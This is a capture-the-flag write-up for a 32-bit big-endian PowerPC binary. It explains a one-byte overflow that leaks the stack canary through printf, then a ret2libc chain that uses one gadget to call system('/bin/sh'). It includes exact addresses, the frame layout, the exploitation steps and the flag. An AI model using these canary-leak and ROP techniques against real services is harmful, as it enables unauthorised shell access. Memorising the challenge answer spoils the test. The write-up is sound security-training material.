# CTF Pawn PWN #Delta — Vault Terminal (PowerPC)

## Category
Pwn — cross-architecture (32-bit big-endian PowerPC), stack-canary leak via `%s`, single-gadget ret2libc/`system("/bin/sh")`

## Summary
`vault` (remote `169.58.126.107:5011`) is a **32-bit big-endian PowerPC**
binary that is **statically linked**, **non-PIE** and **not stripped**. It has
no seccomp filter and contains both `system` and `/bin/sh`, so the goal is a
plain return-to-`system` shell.

`vuln` reads a name into a 64-byte stack buffer with `read(0, buf, 65)`,
overwriting exactly one byte past the buffer — the most-significant byte of
the stack canary. On big-endian glibc the canary terminator is `0x00`, so the
following `printf("Hello, %s\n", buf)` prints the three remaining canary bytes
before hitting the NUL at the end of the buffer region. The second read,
`read(0, buf, 108)`, overflows all the way to the saved link register at
`r31+116`.

The trick that makes this a one-shot chain is the gadget at `0x10022ad0`
(inside `_dl_get_dl_main_map`), which both sets `r3` from a pointer we control
and reloads the LR from our stack:

```
lwz   r3, -0x7fa4(r30)   ; r3 = *(r30 - 0x7fa4)
lwz   r0,  0x14(r1)      ; LR = *(r1 + 0x14)   <- buffer offset 104
lwz   r30, 8(r1)
addi  r1,  r1, 0x10
mtlr  r0
blr                      ; -> system("/bin/sh")
```

A `.got2` slot at `0x100aea8c` happens to hold the pointer `0x10074850`
(the `"/bin/sh"` string). Setting `r30 = 0x100aea8c + 0x7fa4 = 0x100b6a30`
makes `r3 = "/bin/sh"`, and the saved LR slot holds `system`
(`0x100020d0`).

| Symbol / constant | Value |
|---|---|
| ELF class / endian | ELF32, big-endian, PowerPC, `EXEC` |
| `vuln` | `0x100008f0` |
| `main` | `0x10000a80` |
| `system` (`__libc_system` → `do_system`) | `0x100020d0` |
| `"/bin/sh"` string | `0x10074850` |
| `.got2` slot holding `"/bin/sh"` ptr | `0x100aea8c` |
| gadget | `0x10022ad0` |
| `r30` needed | `0x100b6a30` |

### Frame map (relative to the buffer at `r31+28`)

| Offset | Contents |
|---|---|
| 0..63 | filler (`'A'`) |
| 64..67 | stack canary (big-endian, MSB `0x00`) |
| 68..75 | filler |
| 76..79 | saved `r30` → `0x100b6a30` |
| 80..83 | saved `r31` (junk) |
| 84..87 | `r1+0` (junk) |
| 88..91 | saved LR → `0x10022ad0` (gadget) |
| 92..95 | `r1+8` (junk) |
| 96..99 | `r1+0xc` (junk) |
| 100..103 | `r1+0x10` (junk) |
| 104..107 | `r1+0x14` → `0x100020d0` (`system`) |

After the epilogue `r1 = r31_orig + 112`, so `r1+0x14` is buffer offset
`112 + 20 - 28 = 104`, i.e. the last four bytes of the 108-byte read.

## Steps

1. **Recon.** `file vault` reports `ELF 32-bit MSB executable, PowerPC`,
   statically linked, not stripped. `readelf -h` gives `EXEC` (non-PIE),
   entry `0x10000488`. `objdump -d` handles the PowerPC disassembly directly.
   `setup` only calls `_IO_setvbuf` (no seccomp), and `strings` shows
   `/bin/sh`, `system bytes`, etc.
2. **Map `vuln`.** The prologue is `stwu r1,-112(r1)`, canary stored at
   `92(r31)`, buffer at `r31+28`. The state machine performs:
   `printf("Enter your name: ")` → `read(0, buf, 65)` →
   `printf("Hello, %s\n", buf)` → `printf("Leave a message ...")` →
   `read(0, buf, 108)` → `puts("Message received.")` → canary check →
   restore `r30`/`r31`/LR and `blr`.
3. **Leak the canary.** Send exactly 65 bytes (`64 * 'A' + '\x41'`). The
   `0x41` overwrites the canary's MSB (`0x00` on big-endian glibc), so `%s`
   prints the three real canary bytes. Observed remotely:
   `Hello, <65 A's>\x8e\x09\x41\x40\x80\x0d\x44\n` →
   canary `0x008e0941` (the `40 80 0d 44` is constant stack padding, the
   NUL that terminates the string sits right after it).
4. **Find a gadget.** A Capstone scan of `.text` for `...; blr` sequences
   found `0x10022ad0`: `lwz r3,-0x7fa4(r30); lwz r0,0x14(r1);
   lwz r30,8(r1); addi r1,r1,0x10; mtlr r0; blr`. Its LR load is at
   `r1+0x14`, inside the 24 controlled bytes after the return, and its `r3`
   load is `*(r30-0x7fa4)`.
5. **Locate `/bin/sh`.** Searching the raw image for the big-endian pointer
   `0x10074850` found it stored at `0x100aea8c` and `0x100af668` (`.got2`);
   no relocations touch either slot, so the value is fixed. Pick
   `r30 = 0x100aea8c + 0x7fa4 = 0x100b6a30`.
6. **Build the second-stage payload** (108 bytes) with the frame map above and
   send it. The epilogue restores our `r30` and LR, jumps to the gadget, which
   loads `r3 = "/bin/sh"`, sets LR = `system` and branches. `system` inherits
   the still-valid `r2` (TOC) from the running process, so it works without
   any extra setup.
7. **Read the flag.** In the resulting `/bin/sh`,
   `cat /flag/flag.txt` prints the flag.

## Reproduce
```bash
# remote (network access to 169.58.126.107:5011 required)
python3 CTF_Pawn/PWN004_delta/solve.py
# -> [+] FLAG: CTF{c9a9816576849a4aae690a65c1fba37d}
```

The solver has no local-execution mode because no `qemu-ppc` is installed on
the analysis host; every offset was derived statically from `vault` and the
chain was validated directly against the remote service. The solver retries
on transient leaks (a short first read that misses the canary MSB).

## Flag
`CTF{c9a9816576849a4aae690a65c1fba37d}`
